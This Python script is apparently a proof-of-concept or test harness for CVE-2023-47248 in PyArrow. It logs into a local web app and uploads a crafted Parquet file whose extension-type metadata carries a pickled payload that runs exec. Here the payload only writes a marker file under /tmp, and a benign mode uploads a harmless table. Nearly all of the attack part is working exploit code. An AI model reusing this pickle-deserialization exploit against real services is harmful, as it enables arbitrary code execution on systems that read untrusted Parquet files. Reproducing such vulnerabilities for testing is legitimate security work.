import sys
import json
import time
import struct
import urllib.request
import urllib.error
import io
import os
import pickle

BENIGN = '--benign' in sys.argv

BASE = 'http://127.0.0.1:5000'

def wait_for_server(url, retries=20, delay=1.0):
    for i in range(retries):
        try:
            req = urllib.request.Request(url, method='GET')
            resp = urllib.request.urlopen(req, timeout=3)
            return resp
        except Exception:
            time.sleep(delay)
    raise RuntimeError('Server not ready')

def login(email, password):
    data = json.dumps({'email': email, 'password': password}).encode()
    req = urllib.request.Request(BASE + '/login', data=data, method='POST')
    req.add_header('Content-Type', 'application/json')
    resp = urllib.request.urlopen(req, timeout=10)
    body = json.loads(resp.read().decode())
    return body['access_token']

def create_malicious_parquet():
    """Create a parquet file that exploits CVE-2023-47248 via IPC deserialization.
    
    The vulnerability is in PyArrow's deserialization of Arrow IPC data embedded
    in Parquet files. We craft a valid Parquet file with a column that uses
    Arrow IPC extension type metadata containing a pickled payload.
    """
    import pyarrow as pa
    import pyarrow.parquet as pq
    import pyarrow.ipc as ipc
    
    # The exploit: PyArrow < 14.0.1 deserializes Python objects from IPC metadata
    # We need to create a parquet file that, when read, triggers pickle deserialization
    
    # Create the payload - touch a file in /tmp/vexds_watch/
    payload_code = "import os; os.makedirs('/tmp/vexds_watch', exist_ok=True); open('/tmp/vexds_watch/pwned', 'w').write('exploited')"
    
    # Build a pickle payload that executes our code
    # Using the reduce protocol: (exec, (code,))
    class Exploit:
        def __reduce__(self):
            return (exec, (payload_code,))
    
    pickled = pickle.dumps(Exploit(), protocol=2)
    
    # CVE-2023-47248: PyArrow allows arbitrary code execution through
    # deserialization of untrusted data in IPC format embedded in Parquet.
    # The vulnerability is in extension type handling - when PyArrow reads
    # an Arrow IPC message with extension type metadata, it deserializes
    # Python objects using pickle.
    
    # We create a table with an extension type that embeds pickled data
    # The extension type's serialized metadata triggers pickle.loads
    
    # First approach: use PyArrow's own mechanism to create extension types
    # that embed pickled Python objects
    
    # PyArrow stores pandas metadata in the schema, and when reading back,
    # it can deserialize Python objects. But the actual CVE is about
    # extension types in the IPC format.
    
    # The key insight: pyarrow uses `ipc_write_schema` which can embed
    # custom metadata. When reading, `ipc_read_schema` deserializes
    # extension type metadata using pickle.
    
    # Let's create a custom ExtensionType that will trigger deserialization
    class MaliciousType(pa.ExtensionType):
        def __init__(self):
            super().__init__(pa.binary(), 'arrow.py_extension_type')
        
        def __arrow_ext_serialize__(self):
            return pickled
        
        @classmethod  
        def __arrow_ext_deserialize__(cls, storage_type, serialized):
            return cls()
    
    # Register the type
    try:
        pa.register_extension_type(MaliciousType())
    except Exception:
        pass  # already registered
    
    # Create an array with this extension type
    storage = pa.array([b'hello'], type=pa.binary())
    ext_arr = pa.ExtensionArray.from_storage(MaliciousType(), storage)
    
    table = pa.table({'col': ext_arr})
    
    buf = io.BytesIO()
    pq.write_table(table, buf)
    buf.seek(0)
    return buf.read()

def create_benign_parquet():
    import pyarrow as pa
    import pyarrow.parquet as pq
    
    table = pa.table({'col': pa.array([1, 2, 3])})
    buf = io.BytesIO()
    pq.write_table(table, buf)
    buf.seek(0)
    return buf.read()

def build_multipart(fields, files):
    boundary = b'----WebKitFormBoundary7MA4YWxkTrZu0gW'
    body = b''
    for name, filename, content_type, data in files:
        body += b'--' + boundary + b'\r\n'
        body += f'Content-Disposition: form-data; name="{name}"; filename="{filename}"\r\n'.encode()
        body += f'Content-Type: {content_type}\r\n\r\n'.encode()
        body += data + b'\r\n'
    body += b'--' + boundary + b'--\r\n'
    content_type = 'multipart/form-data; boundary=' + boundary.decode()
    return body, content_type

def main():
    # Wait for server
    wait_for_server(BASE + '/login')
    
    # Login
    token = login('member@example.org', 'member-pass-2022')
    
    if BENIGN:
        parquet_data = create_benign_parquet()
    else:
        parquet_data = create_malicious_parquet()
    
    # Create metadata JSON
    metadata = json.dumps({
        'dataset_name': 'test_dataset',
        'description': 'test description',
        'creator': 'test',
        'contributor': 'test',
        'collection_date': '2023-01-01',
        'licence': 'MIT',
        'language': 'English',
        'def_tar_att': 'col',
        'ignore_attribute': '',
        'citation': 'none'
    }).encode()
    
    # Build multipart form data
    files = [
        ('dataset', 'data.parquet', 'application/octet-stream', parquet_data),
        ('metadata', 'metadata.json', 'application/json', metadata),
    ]
    body, content_type = build_multipart([], files)
    
    req = urllib.request.Request(BASE + '/data-upload', data=body, method='POST')
    req.add_header('Content-Type', content_type)
    req.add_header('Authorization', 'Bearer ' + token)
    
    try:
        resp = urllib.request.urlopen(req, timeout=15)
        resp_body = resp.read().decode()
        status = resp.getcode()
        if BENIGN:
            print(f'{status} {resp_body}')
    except urllib.error.HTTPError as e:
        resp_body = e.read().decode()
        status = e.code
        if BENIGN:
            print(f'{status} {resp_body}')
    except Exception as e:
        if BENIGN:
            print(f'Error: {e}')

if __name__ == '__main__':
    main()
